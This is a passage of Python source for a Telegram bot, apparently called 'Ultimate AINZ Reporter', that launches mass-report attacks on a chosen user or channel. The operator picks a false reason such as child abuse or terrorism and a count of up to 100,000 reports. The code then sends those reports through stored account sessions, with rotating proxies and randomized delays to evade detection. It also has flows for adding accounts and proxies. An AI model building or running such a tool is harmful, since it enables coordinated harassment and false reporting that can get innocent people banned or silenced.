async def attack_target(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    target = update.message.text.strip()
    context.user_data["attack_target"] = target

    text = f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('🎯 Target Set')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Select report reason:')}
"""
    await update.message.reply_text(text, reply_markup=PremiumUI.reason_selector())
    return ATTACK_REASON


async def attack_reason(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()

    if query.data == "attack_back_target":
        text = f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('🎯 Launch Mass Report Attack')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter target (@username or t.me/...):')}
"""
        await query.edit_message_text(text, reply_markup=PremiumUI.back_button())
        return ATTACK_TARGET

    reason_code = int(query.data.split("_")[1])
    reasons = {
        1: 'Spam', 2: 'Violence', 3: 'Pornography', 4: 'Child Abuse',
        5: 'Copyright', 6: 'Harassment', 7: 'Impersonation',
        8: 'Illegal Content', 9: 'Terrorism'
    }
    context.user_data["attack_reason"] = reason_code
    context.user_data["attack_reason_name"] = reasons.get(reason_code, 'Spam')

    await query.edit_message_text(
        f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('📊 Attack Parameters')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter total reports (100-100000):')}
""",
        reply_markup=PremiumUI.back_button("attack_back_reason")
    )
    return ATTACK_REPORTS


async def attack_reports(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        total = int(update.message.text.strip())
        total = min(max(100, total), 100000)
    except:
        total = 5000
    context.user_data["attack_reports"] = total

    await update.message.reply_text(
        f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('⏱️ Delay Configuration')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter delay per report (0.1-5s):')}
""",
        reply_markup=PremiumUI.back_button("attack_back_reports")
    )
    return ATTACK_DELAY


async def attack_delay(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        delay = float(update.message.text.strip())
        delay = min(max(0.1, delay), 5.0)
    except:
        delay = 0.5
    context.user_data["attack_delay"] = delay

    await update.message.reply_text(
        f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('🧵 Thread Configuration')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter thread count (1-10):')}
""",
        reply_markup=PremiumUI.back_button("attack_back_delay")
    )
    return ATTACK_THREADS


async def attack_threads(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        threads = int(update.message.text.strip())
        threads = min(max(1, threads), 10)
    except:
        threads = 5
    context.user_data["attack_threads"] = threads

    summary = attack_summary_text(context.user_data)
    await update.message.reply_text(
        summary,
        reply_markup=PremiumUI.confirm_cancel("attack_launch", "attack_cancel")
    )
    return ATTACK_CONFIRM


async def attack_confirm(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()

    if query.data == "attack_cancel":
        return await start(update, context)

    if query.data == "attack_back_reason":
        text = f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('🎯 Target Set')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Select report reason:')}
"""
        await query.edit_message_text(text, reply_markup=PremiumUI.reason_selector())
        return ATTACK_REASON

    if query.data == "attack_back_reports":
        await query.edit_message_text(
            f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('📊 Attack Parameters')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter total reports (100-100000):')}
""",
            reply_markup=PremiumUI.back_button("attack_back_reason")
        )
        return ATTACK_REPORTS

    if query.data == "attack_back_delay":
        await query.edit_message_text(
            f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('⏱️ Delay Configuration')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter delay per report (0.1-5s):')}
""",
            reply_markup=PremiumUI.back_button("attack_back_reports")
        )
        return ATTACK_DELAY

    if query.data == "attack_launch":
        target = context.user_data.get("attack_target")
        reason_code = context.user_data.get("attack_reason", 1)
        total_reports = context.user_data.get("attack_reports", 5000)
        delay = context.user_data.get("attack_delay", 0.5)
        threads = context.user_data.get("attack_threads", 5)
        accounts = AccountStore.load()

        await query.edit_message_text(
            f"🚀 {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Initializing attack...')}\n{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Resolving target entity...')}"
        )

        # Resolve target
        first_session = accounts[0].get('session') if accounts else None
        target_type, target_entity = await resolve_target_backend(target, first_session)

        if not target_entity:
            await query.edit_message_text(
                f"❌ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Failed to resolve target!')}",
                reply_markup=PremiumUI.back_button()
            )
            return MAIN_MENU

        await query.edit_message_text(
            f"✅ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Target resolved!')} {target_entity.id} ({target_type})\n"
            f"⚔️ {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Launching attack...')}"
        )

        # Execute attack
        report_stats = {
            'total': 0,
            'successful': 0,
            'failed': 0,
            'accounts_used': set()
        }

        reports_per_account = max(1, total_reports // len(accounts))
        rounds = max(1, total_reports // (reports_per_account * len(accounts)))
        start_time = time.time()

        progress_msg = await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text=f"⏳ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Attack Progress')}\n[░░░░░░░░░░░░░░░] 0.0%"
        )

        for round_num in range(rounds):
            for account in accounts:
                session = account.get('session')
                phone = account.get('phone', 'Unknown')
                if not session:
                    continue
                for _ in range(reports_per_account):
                    proxy = proxy_manager.get_next()
                    try:
                        success, result = await session_manager.report_with_account(
                            session, target_entity, reason_code, proxy=proxy
                        )
                        if success:
                            report_stats['successful'] += 1
                            report_stats['accounts_used'].add(phone)
                        else:
                            report_stats['failed'] += 1
                        report_stats['total'] += 1

                        # Update progress every 5 reports
                        if report_stats['total'] % 5 == 0:
                            pct = (report_stats['total'] / total_reports) * 100
                            filled = int(15 * pct / 100)
                            bar = '█' * filled + '░' * (15 - filled)
                            elapsed = time.time() - start_time
                            rps = report_stats['total'] / elapsed if elapsed > 0 else 0

                            await context.bot.edit_message_text(
                                chat_id=progress_msg.chat_id,
                                message_id=progress_msg.message_id,
                                text=(
                                    f"⚔️ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('ATTACK IN PROGRESS')}\n"
                                    f"[{bar}] {pct:.1f}%\n"
                                    f"✅ {report_stats['successful']} | ❌ {report_stats['failed']} | "
                                    f"📊 {rps:.1f} r/s | ⏱️ {int(elapsed)}s"
                                )
                            )

                        await asyncio.sleep(delay * random.uniform(0.5, 1.5))
                    except Exception as e:
                        report_stats['failed'] += 1
                        report_stats['total'] += 1
                        await asyncio.sleep(delay)

        duration = int(time.time() - start_time)

        # Final report
        await context.bot.edit_message_text(
            chat_id=progress_msg.chat_id,
            message_id=progress_msg.message_id,
            text=(
                f"🏁 {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('ATTACK COMPLETED')} 🏁\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Total:')} {report_stats['total']:,}\n"
                f"✅ {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Success:')} {report_stats['successful']:,}\n"
                f"❌ {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Failed:')} {report_stats['failed']:,}\n"
                f"👥 {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Accounts:')} {len(report_stats['accounts_used'])}\n"
                f"⏱️ {𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Duration:')} {duration}s"
            )
        )

        send_attack_report(target, total_reports, duration, report_stats)

        await query.edit_message_text(
            f"✅ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Attack finished!')}\n\n"
            f"{𝓢𝓽𝔂𝓵𝓮.𝔣𝔯𝔞𝔨𝔱𝔲𝔯('Returning to main menu...')}",
            reply_markup=PremiumUI.back_button()
        )
        return MAIN_MENU

    return MAIN_MENU


# ─── PROXY FLOW ───────────────────────────────────────────────────────────────
async def proxy_menu_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    data = query.data

    if data == "proxy_add":
        await query.edit_message_text(
            f"""
{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('➕ Add Proxy')}
━━━━━━━━━━━━━━━━━━━━━━━
{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Enter proxy string:')}
{𝓢𝓽𝔂𝓵𝓮.𝚖𝚘𝚗𝚘('Format: socks5://host:port:user:pass')}
""",
            reply_markup=PremiumUI.back_button("proxy_back")
        )
        return PROXY_ADD

    elif data == "proxy_view":
        proxies = proxy_manager.proxies
        if not proxies:
            text = f"⚠️ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('No proxies configured.')}"
        else:
            lines = [f"{𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('📋 PROXY LIST')} ({len(proxies)})\n━━━━━━━━━━━━━━━━━━━━━━━"]
            for i, p in enumerate(proxies[:10], 1):
                lines.append(f"{i}. {p[:50]}...")
            if len(proxies) > 10:
                lines.append(f"... and {len(proxies)-10} more")
            text = "\n".join(lines)
        await query.edit_message_text(text, reply_markup=PremiumUI.proxy_menu())
        return PROXY_MENU

    elif data == "proxy_rotate":
        proxy_manager.rotate()
        await query.edit_message_text(
            f"🔄 {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Proxy rotated!')}\n"
            f"{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('New index:')} {proxy_manager.current_index}",
            reply_markup=PremiumUI.proxy_menu()
        )
        return PROXY_MENU

    elif data in ("proxy_back", "menu_back"):
        return await start(update, context)

    return PROXY_MENU


async def proxy_add(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    proxy_str = update.message.text.strip()
    proxy_manager.add_proxy(proxy_str)
    await update.message.reply_text(
        f"✅ {𝓢𝓽𝔂𝓵𝓮.𝓼𝓬𝓻𝓲𝓹𝓽('Proxy added!')}\n"
        f"{𝓢𝓽𝔂𝓵𝓮.𝐬𝐞𝐫𝐢𝐟('Total proxies:')} {proxy_manager.get_count()}",
        reply_markup=PremiumUI.back_button("proxy_back")
    )
    return PROXY_MENU


# ═══════════════════════════════════════════════════════════════════════════════
# MAIN APPLICATION
# ═══════════════════════════════════════════════════════════════════════════════
def main():
    print("""
╔══════════════════════════════════════════════════════════════════════════════╗
║  𝓤𝓛𝓣𝓘𝓜𝓐𝓣𝓔 𝓐𝓘𝓝𝓩 𝓡𝓔𝓟𝓞𝓡𝓣𝓔𝓡  —  𝓑𝓞𝓣 𝓢𝓣𝓐𝓡𝓣𝓘𝓝𝓖...                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
    """)

    application = Application.builder().token(BOT_TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            MAIN_MENU: [
                CallbackQueryHandler(menu_handler, pattern="^menu_"),
                CallbackQueryHandler(attack_confirm, pattern="^attack_back_"),
                CallbackQueryHandler(proxy_menu_handler, pattern="^proxy_back$")
            ],
            ADD_PHONE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, add_phone),
                CallbackQueryHandler(add_cancel, pattern="^add_cancel$")
            ],
            ADD_CODE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, add_code),
                CallbackQueryHandler(add_cancel, pattern="^add_cancel$")
            ],
            ADD_2FA: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, add_2fa),
                CallbackQueryHandler(add_cancel, pattern="^add_cancel$")
            ],
            ATTACK_TARGET: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, attack_target),
                CallbackQueryHandler(menu_handler, pattern="^menu_back$")
            ],
            ATTACK_REASON: [
                CallbackQueryHandler(attack_reason, pattern="^reason_|^attack_back_target$")
            ],
            ATTACK_REPORTS: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, attack_reports),
                CallbackQueryHandler(attack_confirm, pattern="^attack_back_reason$")
            ],
            ATTACK_DELAY: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, attack_delay),
                CallbackQueryHandler(attack_confirm, pattern="^attack_back_reports$")
            ],
            ATTACK_THREADS: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, attack_threads),
                CallbackQueryHandler(attack_confirm, pattern="^attack_back_delay$")
            ],
            ATTACK_CONFIRM: [
                CallbackQueryHandler(attack_confirm, pattern="^attack_")
            ],
            PROXY_MENU: [
                CallbackQueryHandler(proxy_menu_handler, pattern="^proxy_")
            ],
            PROXY_ADD: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, proxy_add),
                CallbackQueryHandler(proxy_menu_handler, pattern="^proxy_back$")
            ],
        },
        fallbacks=[CommandHandler("start", start)],
    )

    application.add_handler(conv_handler)

    print("✅ Bot polling started. Press Ctrl+C to exit.")
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
